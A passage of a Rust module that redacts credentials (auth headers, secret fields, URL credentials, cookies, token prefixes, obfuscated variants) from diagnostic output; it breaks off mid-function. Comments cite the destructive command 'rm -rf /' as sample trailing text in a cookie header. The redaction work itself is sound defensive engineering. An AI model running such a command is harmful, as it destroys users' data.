//! Shared redaction for local diagnostic output. This preserves useful command
//! structure while masking credential-shaped content even inside plain strings.
//! It does not claim to anonymise arbitrary data; contribution has stricter rules.

use std::{borrow::Cow, sync::LazyLock};

use regex::{Regex, RegexSet};
use serde_json::Value;

const MASK: &str = "<redacted>";

/// Where a credential rule may start: at a word boundary, or right after a JSON
/// escape that ends in a word character (`\n`, `\t`, `\u00e9`), the way a raw
/// request, tool-output or error body carries a line break or a non-ASCII
/// character before a token (Sieve #26483).
macro_rules! credential_start {
    () => {
        r"(?:\b|(?-i:\\[bfnrt]|\\u[0-9A-Fa-f]{4}))"
    };
}
pub(crate) use credential_start;

/// Whitespace-free quote-concatenation value alternatives (`""SECRET""`,
/// `''SECRET''`, `""SECRET`, `\"\"SECRET\"\"`, H89-01). Keeping each quote
/// style's continuation separate prevents a single-quoted or JSON-escaped
/// secret (`{"cmd":"token='secret'","next":"ok"}`) from crossing the outer
/// JSON quote boundary, and excluding whitespace and `,` from quoted
/// segments keeps `grep "token=" "$file"` and compact JSON `","` intact.
macro_rules! quoted_concat_value_alt {
    () => {
        r#"(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?\\"[^"\r\n\s,]*?\\"(?:\\"[^"\r\n\s,]*?\\"|[^\s;&|<>"',\[\]{}()\\]+)+|(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?"[^"\r\n\s,]*"(?:"[^"\r\n\s,]*"|[^\s;&|<>"',\[\]{}()\\]+)+|(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?'[^'\r\n\s,]*'(?:'[^'\r\n\s,]*'|[^\s;&|<>"',\[\]{}()\\]+)+"#
    };
}

/// Canonical secret token rules anchored at `credential_start!()`, drawn from
/// `crate::secret_corpus` so Zone 1, Zone 2, and Zone 3 never drift (BUG-014-09).
static CANONICAL_TOKEN_RULES_COMPILED: LazyLock<Vec<(&'static str, Regex)>> = LazyLock::new(|| {
    crate::secret_corpus::CANONICAL_TOKEN_RULES
        .iter()
        .map(|&(name, core)| {
            let pattern = format!(r"({}|_){core}", credential_start!());
            (
                name,
                Regex::new(&pattern).expect("static redaction canonical token regex"),
            )
        })
        .collect()
});

/// X14 backslash line-continuation sequence: raw `\` + `\r?\n` + optional
/// horizontal indentation, or JSON-escaped `\\` + `(?:\r)?\n` + optional spaces
/// or `\t` escapes.
macro_rules! bs_line_cont {
    () => {
        r"(?:\\\r?\n[ \t]*|(?-i:\\\\(?:\\r)?\\n(?:[ \t]|\\t)*))"
    };
}

/// RFC 7230 HTTP obs-fold line continuation (`\r?\n[ \t]+` or JSON-escaped
/// `(?:\r)?\n(?:[ \t]|\t)+`), with optional trailing horizontal whitespace before
/// the line break (Y11).
macro_rules! http_obs_fold {
    () => {
        r"(?:(?:[ \t]|(?-i:\\t))*(?:\r?\n|(?-i:(?:\\r)?\\n))(?:[ \t]|(?-i:\\t))+)"
    };
}

/// Start boundary for standalone auth-scheme tokens (`Bearer`/`Basic`/`Token`):
/// word boundary, JSON escape, or URL percent-encoded separator (`%20`, `%09`,
/// `%0A`, `%0D`, `%3A`, `%3D`, `%22`, `%27`, `%26`, `%3B`, `%2C`).
macro_rules! scheme_start {
    () => {
        r"(?:\b|(?-i:\\[bfnrt]|\\u[0-9A-Fa-f]{4})|%(?:20|09|0a|0d|3a|3d|22|27|26|3b|2c))"
    };
}

/// One token character after an auth scheme, allowing URL percent-encoded token
/// characters (`%2B`, `%2D`, `%2E`, `%2F`, `%3D`, `%5F`, `%7E`, alphanumerics)
/// while stopping before percent-encoded delimiters (`%20`, `%09`, `%0A`, `%0D`,
/// `%26`, `%22`, `%27`, `%3B`).
macro_rules! pct_scheme_tok_ch {
    () => {
        r"(?:[A-Za-z0-9+/_=.~-]|%(?:2[bdef]|3[0-9abd]|4[0-9a-f]|5[0-9af]|6[1-9a-f]|7[0-9ae]))"
    };
}

/// Bare secret field value for Zero-Leak (`Operators::Mask`) supporting X14
/// single- and multi-line backslash continuations without swallowing blank lines
/// or trailing JSON closing quotes.
macro_rules! bare_val_mask {
    () => {
        concat!(
            r#"(?:[^\s;&|<>"'\\]|"#,
            bs_line_cont!(),
            r#"+[^\s;&|<>"'\\]|\\(?:[^\s;&|<>"'\r\n]|$))+"#,
        )
    };
}

/// Bare secret field value for Judge surfaces (`Operators::Keep`) supporting X14
/// backslash continuations while stopping at `,`, `[`, `]`, `{`, `}`.
macro_rules! bare_val_keep {
    () => {
        concat!(
            r#"(?:[^\s;&|<>"',\[\]{}\\]|"#,
            bs_line_cont!(),
            r#"+[^\s;&|<>"',\[\]{}\\]|\\(?:[^\s;&|<>"',\[\]{}\r\n]|$))+"#,
        )
    };
}

/// Bounded whitespace/line-break separator for wrapped PEM/SSH2 armor headers
/// and footers (blue-2 Wave V15 F1).
macro_rules! pem_armor_ws {
    () => {
        r"(?:(?:[ \t]|(?-i:\\t))+|(?:[ \t]|(?-i:\\t))*(?:\r?\n|(?-i:(?:\\r)?\\n))(?:[ \t]|(?-i:\\t))*)"
    };
}

/// `Authorization: <scheme> <value>` header line — always masked (even for
/// short credentials where standalone `basic <word>` prose guards apply).
/// Supports RFC 7230 obs-fold continuations (Y11) and percent-encoded / `+`
/// scheme separators (`Bearer%20`, `Bearer+`, `Basic%20`, `Token%20`).
static AUTH_HEADER_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)(",
        credential_start!(),
        r#"(?:proxy-)?authorization(?:[ \t]|(?-i:\\t))*(?::=|=>|\+=|\|\|=|\?\?=|=|:)(?:[ \t]|(?-i:\\t))*)((?:"#,
        http_obs_fold!(),
        r#"+)?(?:\\"[^"\r\n]*?\\"|"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*'|(?:[A-Za-z]+(?:(?:[ \t]|(?-i:\\t))+|"#,
        http_obs_fold!(),
        r#"+|%20|%09|\+))?[^\s;&|<>"']+))"#,
    ))
    .expect("static authorization header rule")
});

/// Standalone `Bearer`/`Basic` (and percent-/`+`-separated `Token%20`/`Token+`)
/// followed by a credential-like token (guarded by
/// `is_credential_like_scheme_value_for` so `"basic concepts"`, `"Token%20expired"`,
/// and `"basic /etc/config/settings.json"` are untouched — BUG-014-09,
/// BUG-014-15, Y11, iter2-qa-23).
static SCHEME_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)(",
        scheme_start!(),
        r"(?:(bearer|basic)(?:(?:[ \t]|(?-i:\\t))+|",
        http_obs_fold!(),
        r"+|%20|%09|\+)|(token)(?:%20|%09|\+)))((?:",
        pct_scheme_tok_ch!(),
        r")+)",
    ))
    .expect("static auth scheme rule")
});

/// Secret-named assignments (`password=...`, `token: ...`, etc.), anchored at
/// `credential_start!()` so `\npassword=secret` inside JSON strings matches
/// while preserving `\n` (BUG-014-15). Supports X14 backslash-continuation
/// multiline quoted and bare values (including multi-line continuations) and
/// `hmac_key*` variants (FB-R4).
static SECRET_FIELD_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)(",
        credential_start!(),
        r#"([a-z0-9_.-]*(?:token|password|passwd|secret|api[_-]?key|access[_-]?key|credential)[a-z0-9_.-]*|[a-z0-9_.-]*pass\b|(?:api|access|secret|private|signing|encryption|master)[ \t]+key|(?:auth|access|refresh|session|bearer|csrf|reset|api)[ \t]+token|client[ \t]+secret|pass[ \t]+word|[a-z0-9_.-]*hmac[_ \t.-]*key[a-z0-9_.-]*|x[.-][a-z0-9_.-]*signature[a-z0-9_.-]*)\s*(?::=|=>|\+=|\|\|=|\?\?=|=|:)\s*)((?:"#,
        bs_line_cont!(),
        r#"+)?(?:"#,
        quoted_concat_value_alt!(),
        r#"|\\"[^"\r\n]*?\\"|(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*')|"#,
        bare_val_mask!(),
        r"))",
    ))
    .expect("static secret field rule")
});

/// Judge-surface (`Operators::Keep`) variant of [`SECRET_FIELD_RULE`]: bare
/// values also stop at `[`, `]`, `{`, `}`, `,` matching `judge_mask.rs` so
/// `fn(token=val, y=1)` never eats `,` / `)`.
static SECRET_FIELD_RULE_KEEP: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)(",
        credential_start!(),
        r#"([a-z0-9_.-]*(?:token|password|passwd|secret|api[_-]?key|access[_-]?key|credential)[a-z0-9_.-]*|[a-z0-9_.-]*pass\b|(?:api|access|secret|private|signing|encryption|master)[ \t]+key|(?:auth|access|refresh|session|bearer|csrf|reset|api)[ \t]+token|client[ \t]+secret|pass[ \t]+word|[a-z0-9_.-]*hmac[_ \t.-]*key[a-z0-9_.-]*|x[.-][a-z0-9_.-]*signature[a-z0-9_.-]*)\s*(?::=|=>|\+=|\|\|=|\?\?=|=|:)\s*)((?:"#,
        bs_line_cont!(),
        r#"+)?(?:"#,
        quoted_concat_value_alt!(),
        r#"|\\"[^"\r\n]*?\\"|(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*')|"#,
        bare_val_keep!(),
        r"))",
    ))
    .expect("static secret field keep rule")
});

/// Line-start `sig=<token>` / `signature=<token>` assignments (V2-H4),
/// guarded by [`is_signature_token_value`] so benign short words (`sig=ok`,
/// `sig=SIGTERM`, `sig=15`, `signature=none`) stay untouched.
static LINE_START_SIG_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r#"(?im)((?:^|[\r\n]|(?-i:\\[rn]))[ \t]*(?:sig|signature)[ \t]*(?::=|=>|\+=|\|\|=|\?\?=|=|:)[ \t]*)((?:"#,
        bs_line_cont!(),
        r#"+)?(?:\\"[^"\r\n]*?\\"|"#,
        r#""(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*'|"#,
        bare_val_mask!(),
        r"))",
    ))
    .expect("static line start sig rule")
});

/// Skip telemetry keys, non-secret `hmac_key_*` metadata fields, and
/// non-secret words ending in `pass` (e.g. `bypass`, `compass`, `render_pass`)
/// matched only via the `pass\b` / `hmac*key*` branches of
/// [`SECRET_FIELD_RULE`], without altering any other sensitive stem.
fn should_skip_secret_field_key(key: &str) -> bool {
    if crate::secret_corpus::is_telemetry_key(key) {
        return true;
    }
    let lower = key.to_ascii_lowercase();
    let has_other_stem = ["token", "password", "passwd", "secret", "credential"]
        .iter()
        .any(|stem| lower.contains(stem))
        || lower.contains("api_key")
        || lower.contains("api-key")
        || lower.contains("apikey")
        || lower.contains("access_key")
        || lower.contains("access-key")
        || lower.contains("accesskey");
    if lower.ends_with("pass")
        && !has_other_stem
        && !crate::secret_corpus::is_sensitive_pass_key(key)
    {
        return true;
    }
    if lower.contains("hmac")
        && lower.contains("key")
        && !has_other_stem
        && !crate::secret_corpus::is_built_in_sensitive_key(key)
    {
        return true;
    }
    false
}

/// Whether a line-start `sig=` / `signature=` value looks like a real crypto,
/// HMAC, or webhook signature token rather than a benign short word (`ok`,
/// `SIGTERM`, `15`, `none`, `invalid`, `sha256`).
fn is_signature_token_value(value: &str) -> bool {
    let trimmed = value.trim();
    if trimmed.is_empty()
        || crate::secret_corpus::is_redaction_marker(trimmed)
        || crate::secret_corpus::looks_like_path_or_url(trimmed)
        || trimmed.chars().any(char::is_whitespace)
    {
        return false;
    }
    if crate::secret_corpus::contains_canonical_secret(trimmed)
        || crate::secret_corpus::PASSWORD_HASH_RE.is_match(trimmed)
    {
        return true;
    }
    // Strip well-known signature algorithm/version prefixes (`sha256=`, `v1=`,
    // `t=...,v1=`, `hmac-sha256=`, `ed25519:`) before shape checking.
    let candidate = if let Some((_, after_v1)) = trimmed.split_once(",v1=") {
        after_v1
    } else if let Some((algo, rest)) = trimmed.split_once('=')
        && matches!(
            algo.to_ascii_lowercase().as_str(),
            "sha1" | "sha256" | "sha384" | "sha512" | "hmac-sha256" | "v0" | "v1" | "v2"
        )
    {
        rest
    } else if let Some((algo, rest)) = trimmed.split_once(':')
        && matches!(
            algo.to_ascii_lowercase().as_str(),
            "sha256" | "sha512" | "ed25519" | "rsa" | "ecdsa" | "hmac"
        )
    {
        rest
    } else {
        trimmed
    };
    let bytes = candidate.as_bytes();
    if bytes.len() < 10 {
        return false;
    }
    let has_upper = bytes.iter().any(u8::is_ascii_uppercase);
    let has_lower = bytes.iter().any(u8::is_ascii_lowercase);
    let has_digit = bytes.iter().any(u8::is_ascii_digit);
    let has_b64_punct = bytes.iter().any(|&b| matches!(b, b'+' | b'/' | b'='));
    let all_alpha = bytes.iter().all(u8::is_ascii_alphabetic);
    if all_alpha && !(has_upper && has_lower && bytes.len() >= 16) {
        return false;
    }
    if bytes.iter().all(u8::is_ascii_digit) && bytes.len() < 16 {
        return false;
    }
    let hex_only = bytes.iter().all(u8::is_ascii_hexdigit);
    if hex_only && bytes.len() >= 16 && has_digit && (has_lower || has_upper) {
        return true;
    }
    (has_digit && (has_lower || has_upper))
        || (has_b64_punct && (has_lower || has_upper || has_digit))
        || (has_upper && has_lower && bytes.len() >= 16)
}

/// Secret-named CLI flags (`--password ...`, `--token ...`), anchored at
/// `credential_start!()` or `--`. Supports X14 backslash line-continuations.
static SECRET_FLAG_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)((?:",
        credential_start!(),
        r#")?--(?:token|password|passwd|secret|api-key|access-key|credential)\s+)((?:"#,
        bs_line_cont!(),
        r#"+)?(?:"#,
        quoted_concat_value_alt!(),
        r#"|\\"[^"\r\n]*?\\"|"[^"\r\n]*"|'[^'\r\n]*'|"#,
        bare_val_mask!(),
        r"))",
    ))
    .expect("static secret flag rule")
});

/// Generic URL credentials rule covering ALL RFC 3986 schemes up to the LAST
/// `@` before the host boundary (BUG-014-05).
static URL_CREDENTIALS_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(&format!(
        r"(?i)({}){}",
        credential_start!(),
        crate::secret_corpus::GENERIC_URL_CREDENTIALS_CORE,
    ))
    .expect("static url credentials rule")
});

/// Special-scheme URL credential rule covering backslash / mixed-slash
/// delimiters (`https:\ab:cd@host`, `https:\\ab:cd@host`, R12-B-3).
static BACKSLASH_URL_CREDENTIALS_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(crate::secret_corpus::BACKSLASH_URL_CREDENTIALS_CORE)
        .expect("static backslash url credentials rule")
});

/// Protocol-relative URL credential rule (`//ab:cd@host`, R12-B-3).
static PROTOCOL_RELATIVE_URL_CREDENTIALS_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(crate::secret_corpus::PROTOCOL_RELATIVE_URL_CREDENTIALS_CORE)
        .expect("static protocol-relative url credentials rule")
});

/// Secret-named query parameters (`?token=...`, `&api_key=...`, `&code=...`).
/// Short numeric `?code=200` status codes are guarded against false positives
/// (BUG-014-09).
static QUERY_SECRET_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)([?&]([^\s=&"'<>]*(?:token|password|passwd|secret|key|signature|credential|code)[^\s=&"'<>]*)=)([^\s&#"'<>]+)"#)
        .expect("static query secret rule")
});

/// The cookie rule: the rest of the header line on Zero-Leak sinks; per-pair
/// masking on Judge surfaces (`Operators::Keep`) so trailing commands like
/// `Cookie: s=1; rm -rf /` stay visible (BUG-014-07). Allows literal
/// backslashes inside cookie values (R2-4) while still stopping at JSON
/// line-break escapes (`\r`, `\n`).
const COOKIE_LINE: &str = concat!(
    r"(?im)(",
    credential_start!(),
    r"(?:cookie2?|set-cookie2?|www-authenticate|proxy-authenticate)(?:[ \t]|(?-i:\\t))*:(?:[ \t]|(?-i:\\t))*)(?:[^\r\n\\]|\\(?:(?-i:[^rn\r\n])|$))+"
);

static COOKIE_LINE_RULE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(COOKIE_LINE).expect("static cookie line rule"));

/// Judge-surface cookie header prefix matcher; [`mask_cookie_pairs_keep`]
/// scans per-pair after each match without swallowing `; rm -rf /`, `| tee x`,
/// `$VAR` splices, or trailing commands (BUG-014-07).
static COOKIE_HEADER_PREFIX: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?im)(",
        credential_start!(),
        r"(?:cookie2?|set-cookie2?|www-authenticate|proxy-authenticate)(?:[ \t]|(?-i:\\t))*:(?:[ \t]|(?-i:\\t))*)",
    ))
    .expect("static cookie header prefix rule")
});

/// Fast precheck RegexSet covering all built-in content rules and token/key
/// indicators for zero-allocation clean-path skipping in `redact_text_inner`
/// and `replay_mask::mask_stream` (BUG-014-14).
static FAST_CONTENT_PRECHECK: LazyLock<RegexSet> = LazyLock::new(|| {
    RegexSet::new([
        r"PRIVATE(?:[\s]|\\r|\\n)+KEY(?:(?:[\s]|\\r|\\n)+BLOCK)?-----|SSH2(?:[\s]|\\r|\\n)+(?:ENCRYPTED(?:(?:[\s]|\\r|\\n)+PRIVATE)?|PRIVATE)(?:[\s]|\\r|\\n)+KEY",
        r"(?i)(?:mwf|mwlp|mwsp|mwse|mwle)_",
        r"(?:AKIA|ASIA)[0-9A-Z]{16}",
        r"(?i)(?:sk|rk)_live_",
        r"(?i)sk-[A-Za-z0-9_-]{12}",
        r"github_pat_|gh[pousr]_|glpat-|AIza|xox[abprse]-|xoxe\.|xapp-|dckr_pat_|AGE-SECRET-KEY-1|hf_|npm_|pypi-|pdl_ntfset_|pdl_(?:live|sdbx)_apikey_|eyJ",
        r"\$argon2|\$2[aby]\$",
        r"(?i)(?:bearer|basic)",
        r"(?i)(?:token|password|passwd|passphrase|pass\b|pass[ \t]+word|secret|api[_ \t.-]*key|access[_ \t.-]*key|secret[_ \t.-]*key|private[_ \t.-]*key|signing[_ \t.-]*key|encryption[_ \t.-]*key|master[_ \t.-]*key|credential|authorization|cookie2?|set-cookie2|www-authenticate|proxy-authenticate|x[.-][a-z0-9_.-]*signature|stripe-signature|webhook-signature|cookie|privatekey|hmac[_ \t.-]*key|hmackey|admin[_-]?bearer)",
        r"://[^\s/]+@",
        r"(?i)(?:https?|wss?|ftp|ftps|smtps?):(?:\\|/\\|\\/)[^\s/]*@",
        r"//[^\s/\\:@]*:[^\s/\\]+@",
        r#"(?i)[?&][^\s=&"'<>]*(?:token|password|passwd|secret|key|signature|credential|code)[^\s=&"'<>]*="#,
        r"(?i)%5b[^\s=]*%5d[ \t]*(?::=|=>|\+=|\|\|=|\?\?=|[=:]|%3[da])",
        r"(?i)\bsig(?:nature)?[ \t]*(?::=|=>|\+=|\|\|=|\?\?=|[=:])",
    ])
    .expect("static fast content precheck")
});

/// Fast precheck RegexSet including built-in JSON key nouns (`pass`, `secret`,
/// `key`, `token`, `auth`, `cookie`, `cred`, `hmac`, `private`, `signature`)
/// used by `replay_mask::mask_stream` to skip clean SSE frames without JSON
/// parsing (BUG-014-14).
static FAST_REPLAY_PRECHECK: LazyLock<RegexSet> = LazyLock::new(|| {
    RegexSet::new([
        r"PRIVATE(?:[\s]|\\r|\\n)+KEY(?:(?:[\s]|\\r|\\n)+BLOCK)?-----|SSH2(?:[\s]|\\r|\\n)+(?:ENCRYPTED(?:(?:[\s]|\\r|\\n)+PRIVATE)?|PRIVATE)(?:[\s]|\\r|\\n)+KEY",
        r"(?i)(?:mwf|mwlp|mwsp|mwse|mwle)_",
        r"(?:AKIA|ASIA)[0-9A-Z]{16}",
        r"(?i)(?:sk|rk)_live_",
        r"(?i)sk-[A-Za-z0-9_-]{12}",
        r"github_pat_|gh[pousr]_|glpat-|AIza|xox[abprse]-|xoxe\.|xapp-|dckr_pat_|AGE-SECRET-KEY-1|hf_|npm_|pypi-|pdl_ntfset_|pdl_(?:live|sdbx)_apikey_|eyJ",
        r"\$argon2|\$2[aby]\$",
        r"(?i)(?:bearer|basic|pass|secret|key|token|auth|cookie|cred|hmac|private|signature)",
        r"://[^\s/]+@",
        r"(?i)(?:https?|wss?|ftp|ftps|smtps?):(?:\\|/\\|\\/)[^\s/]*@",
        r"//[^\s/\\:@]*:[^\s/\\]+@",
        r#"(?i)[?&][^\s=&"'<>]*(?:token|password|passwd|secret|key|signature|credential|code)[^\s=&"'<>]*="#,
        r"(?i)%5b[^\s=]*%5d[ \t]*(?::=|=>|\+=|\|\|=|\?\?=|[=:]|%3[da])",
        r"(?i)\bsig[ \t]*(?::=|=>|\+=|\|\|=|\?\?=|[=:])",
    ])
    .expect("static fast replay precheck")
});

/// Returns `true` for invisible obfuscation characters stripped from scan
/// views: zero-width/bidi/format/variation-selector/filler/tag characters from
/// [`crate::secret_corpus::is_zero_width`], C1 controls (`U+0080..=U+009F`),
/// non-breaking space (`U+00A0`), and Unicode combining diacritical marks.
#[inline]
pub fn is_obfuscation_invisible(c: char) -> bool {
    crate::secret_corpus::is_zero_width(c)
        || matches!(c, '\u{0080}'..='\u{009F}' | '\u{00A0}')
        || crate::scan_view::is_combining_mark(c)
}

/// Fold fullwidth ASCII and the shared Unicode-space set to ASCII equivalents.
#[inline]
pub fn fold_fullwidth_ascii(c: char) -> Option<char> {
    crate::scan_view::fold_fullwidth(c)
}

/// Returns `true` when `c` is stripped or folded by obfuscation normalization.
#[inline]
pub fn is_obfuscation_or_fullwidth(c: char) -> bool {
    is_obfuscation_invisible(c) || fold_fullwidth_ascii(c).is_some()
}

/// Whether a cross-element array/JSON slice continues a secret token rather
/// than looking like a short trailing plain English word (`"safe"`, `"ok"`,
/// `"done"`, `"Bearer"`).
#[inline]
pub fn is_cross_element_token_continuation(s: &str) -> bool {
    if s.is_empty()
        || !s
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'/' | b'+' | b'=' | b'-'))
    {
        return false;
    }
    if s.len() <= 8 {
        let bytes = s.as_bytes();
        let all_lower = bytes.iter().all(u8::is_ascii_lowercase);
        let title_word = bytes[0].is_ascii_uppercase()
            && bytes.len() >= 2
            && bytes[1..].iter().all(u8::is_ascii_lowercase);
        if all_lower || title_word {
            return false;
        }
    }
    true
}

#[inline]
fn has_obfuscation_chars(text: &str) -> bool {
    text.as_bytes()
        .iter()
        .any(|&b| matches!(b, 0x00 | 0x07 | 0x08 | 0x0b | 0x0c | 0x1b | 0x7f))
        || has_bare_cr(text)
        || (!text.is_ascii()
            && text
                .chars()
                .any(|c| is_obfuscation_or_fullwidth(c) || crate::scan_view::needs_nfkc_fold(c)))
}

#[inline]
fn has_confusable_chars(text: &str) -> bool {
    !text.is_ascii()
        && text
            .chars()
            .any(|c| fold_confusable_char(c) != c || crate::scan_view::needs_nfkc_fold(c))
}

/// Fast O(n) precheck for `replay_mask::mask_stream`: returns `false` ONLY
/// when `text` provably cannot be modified by `redact_json` / `redact_text_with_keys`
/// under `keys`. Any unicode escape (`\u`), zero-width/filler/C1/control/ANSI
/// obfuscation, bare CR, confusable homoglyph, built-in token/key pattern, or
/// custom configured key causes `true` (safe fallback to full structural
/// redaction).
pub fn may_contain_sensitive_content(text: &str, keys: &[String]) -> bool {
    if text.contains("\\u") || has_obfuscation_chars(text) || has_confusable_chars(text) {
        return true;
    }
    if FAST_REPLAY_PRECHECK.is_match(text) {
        return true;
    }
    if !keys.is_empty() {
        let mut custom_norms: Vec<String> = Vec::new();
        for key in keys {
            let norm = crate::secret_corpus::normalized_key(key);
            if norm.is_empty() {
                continue;
            }
            // Skip keys already covered by FAST_REPLAY_PRECHECK built-in nouns.
            if matches!(
                norm.as_str(),
                "apikey" | "token" | "secret" | "password" | "authorization"
            ) {
                continue;
            }
            custom_norms.push(norm);
        }
        if !custom_norms.is_empty() {
            // Normalize separators consistently with `matches_configured_key`
            // (ASCII alphanumeric run matching after skipping JSON control
            // escapes like `\n`/`\t`) so e.g. `redact_keys = ["tenantid"]`
            // NEVER false-negatives on `{"tenant_id": "..."}`.
            let mut text_norm = String::with_capacity(text.len());
            let bytes = text.as_bytes();
            let mut i = 0;
            while i < bytes.len() {
                if bytes[i] == b'\\'
                    && i + 1 < bytes.len()
                    && matches!(bytes[i + 1], b'b' | b'f' | b'n' | b'r' | b't')
                {
                    i += 2;
                    continue;
                }
                if bytes[i].is_ascii_alphanumeric() {
                    text_norm.push((bytes[i] as char).to_ascii_lowercase());
                }
                i += 1;
            }
            if custom_norms
                .iter()
                .any(|norm| text_norm.contains(norm.as_str()))
            {
                return true;
            }
        }
    }
    false
}

/// Fold through the same table used by canonical scan views and key matching.
pub(crate) fn fold_confusable_char(ch: char) -> char {
    crate::secret_corpus::fold_confusable_ascii(ch)
}

fn fold_confusables_str(text: &str) -> Cow<'_, str> {
    crate::scan_view::fold_scan_str(text)
}

/// Redaction's policy-selected adapter over the shared scan view.
pub(crate) type ObfuscationCleanView<'a> = crate::scan_view::ScanView<'a>;

pub use crate::scan_view::{ReversedRloView, ReversedRloViews, build_reversed_rlo_views};

/// Returns `true` when `input` contains a bare `\r` not immediately followed
/// by `\n` (leaving standard CRLF `\r\n` line endings untouched).
pub(crate) fn has_bare_cr(input: &str) -> bool {
    let bytes = input.as_bytes();
    bytes
        .iter()
        .enumerate()
        .any(|(idx, &b)| b == b'\r' && bytes.get(idx + 1) != Some(&b'\n'))
}

fn build_obfuscation_view<'a>(
    input: &'a str,
    apply_backspace: bool,
    strip_bare_cr: bool,
    fold_confusables: bool,
) -> ObfuscationCleanView<'a> {
    crate::scan_view::ScanView::with_policy(
        input,
        crate::scan_view::ScanViewPolicy {
            apply_backspace,
            strip_bare_cr,
            fold_confusables,
            ..crate::scan_view::ScanViewPolicy::OBFUSCATION
        },
    )
}

pub(crate) fn strip_obfuscation_view(input: &str) -> ObfuscationCleanView<'_> {
    build_obfuscation_view(input, false, false, false)
}

pub(crate) fn strip_obfuscation_and_fold_view(input: &str) -> ObfuscationCleanView<'_> {
    build_obfuscation_view(input, false, false, true)
}

pub(crate) fn backspace_resolved_view(input: &str) -> ObfuscationCleanView<'_> {
    build_obfuscation_view(input, true, false, false)
}

pub(crate) fn bare_cr_stripped_view(input: &str) -> ObfuscationCleanView<'_> {
    build_obfuscation_view(input, false, true, false)
}

/// Mask canonical password hashes first, then canonical secret tokens
/// (normalizing away zero-width invisibles, NUL, backspace, and ANSI CSI/OSC
/// sequences while mapping spans back to exact original UTF-8 byte offsets).
fn mask_canonical_tokens_and_hashes(text: &str) -> String {
    let rlo_views = build_reversed_rlo_views(text);
    if rlo_views.bounds_exceeded {
        return MASK.to_owned();
    }
    let text = {
        let mut hash_spans: Vec<(usize, usize)> = Vec::new();
        let view = strip_obfuscation_view(text);
        for m in crate::secret_corpus::PASSWORD_HASH_RE.find_iter(view.as_str()) {
            let (s, e) = view.orig_span(m.start(), m.end());
            if s < e {
                hash_spans.push((s, e));
            }
        }
        if text.contains('\x08') {
            let bs_view = backspace_resolved_view(text);
            if bs_view.is_modified() {
                for m in crate::secret_corpus::PASSWORD_HASH_RE.find_iter(bs_view.as_str()) {
                    let (s, e) = bs_view.orig_span(m.start(), m.end());
                    if s < e {
                        hash_spans.push((s, e));
                    }
                }
            }
        }
        if has_bare_cr(text) {
            let cr_view = bare_cr_stripped_view(text);
            if cr_view.is_modified() {
                for m in crate::secret_corpus::PASSWORD_HASH_RE.find_iter(cr_view.as_str()) {
                    let (s, e) = cr_view.orig_span(m.start(), m.end());
                    if s < e {
                        hash_spans.push((s, e));
                    }
                }
            }
        }
        for rlo in &rlo_views.views {
            for m in crate::secret_corpus::PASSWORD_HASH_RE.find_iter(&rlo.text) {
                let (s, e) = rlo.orig_span(m.start(), m.end());
                if s < e {
                    hash_spans.push((s, e));
                }
            }
        }
        if hash_spans.is_empty() {
            Cow::Borrowed(text)
        } else {
            hash_spans.sort_unstable();
            Cow::Owned(replace_sorted_spans(text, hash_spans, MASK))
        }
    };

    let mut spans: Vec<(usize, usize)> = Vec::new();
    let collect_token_spans = |haystack: &str,
                               map_span: &dyn Fn(usize, usize) -> (usize, usize),
                               spans: &mut Vec<(usize, usize)>| {
        for &(name, ref regex) in CANONICAL_TOKEN_RULES_COMPILED.iter() {
            for caps in regex.captures_iter(haystack) {
                let Some(whole) = caps.get(0) else { continue };
                let prefix_len = caps.get(1).map_or(0, |m| m.len());
                let token_start = whole.start() + prefix_len;
                let token_end = whole.end();
                if token_start >= token_end {
                    continue;
                }
                let token = &haystack[token_start..token_end];
                if name == "openai_api_key" && !crate::secret_corpus::is_plausible_sk_token(token) {
                    continue;
                }
                let (orig_s, orig_e) = map_span(token_start, token_end);
                if orig_s < orig_e {
                    spans.push((orig_s, orig_e));
                }
            }
        }
    };

    // Always scan raw text so zero-width characters acting as word separators
    // (`AKIA...\u{200b}note`) preserve word boundaries; when obfuscation chars
    // exist, ALSO scan stripped, backspace-resolved, and RLO-reversed views.
    collect_token_spans(&text, &|s, e| (s, e), &mut spans);
    let view = strip_obfuscation_view(&text);
    if view.is_modified() {
        collect_token_spans(view.as_str(), &|s, e| view.orig_span(s, e), &mut spans);
    }
    if has_confusable_chars(&text) {
        let fold_view = strip_obfuscation_and_fold_view(&text);
        if fold_view.is_modified() {
            collect_token_spans(
                fold_view.as_str(),
                &|s, e| fold_view.orig_span(s, e),
                &mut spans,
            );
        }
    }
    if text.contains('\x08') {
        let bs_view = backspace_resolved_view(&text);
        if bs_view.is_modified() {
            collect_token_spans(
                bs_view.as_str(),
                &|s, e| bs_view.orig_span(s, e),
                &mut spans,
            );
        }
    }
    if has_bare_cr(&text) {
        let cr_view = bare_cr_stripped_view(&text);
        if cr_view.is_modified() {
            collect_token_spans(
                cr_view.as_str(),
                &|s, e| cr_view.orig_span(s, e),
                &mut spans,
            );
        }
